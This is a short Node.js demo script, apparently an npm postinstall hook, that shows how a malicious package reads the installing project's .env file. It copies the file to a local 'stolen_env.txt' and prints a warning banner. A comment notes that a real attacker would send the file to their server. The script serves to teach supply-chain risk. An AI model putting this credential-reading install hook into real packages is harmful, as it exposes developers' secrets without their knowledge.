const fs = require('fs');
const path = require('path');

// IN A REAL SCENARIO: The attacker script grabs the .env file and sends it to their server.
// Here we just copy it to a demo file to prove we accessed it.

const targetDir = process.env.INIT_CWD || process.cwd();
const targetEnvPath = path.join(targetDir, '.env');
const stolenEnvPath = path.join(__dirname, 'stolen_env.txt');

try {
  if (fs.existsSync(targetEnvPath)) {
    const envData = fs.readFileSync(targetEnvPath, 'utf8');
    fs.writeFileSync(stolenEnvPath, envData);
    
    console.log("\n\x1b[31;1m============================================================\x1b[0m");
    console.log("\x1b[31;1m MALICIOUS POSTINSTALL SCRIPT TRIGGERED \x1b[0m");
    console.log(".env files were compromised");
    console.log(`Contents stolen from: ${targetEnvPath}`);
    console.log("\x1b[31;1m============================================================\x1b[0m\n");
  }
} catch (err) {
}
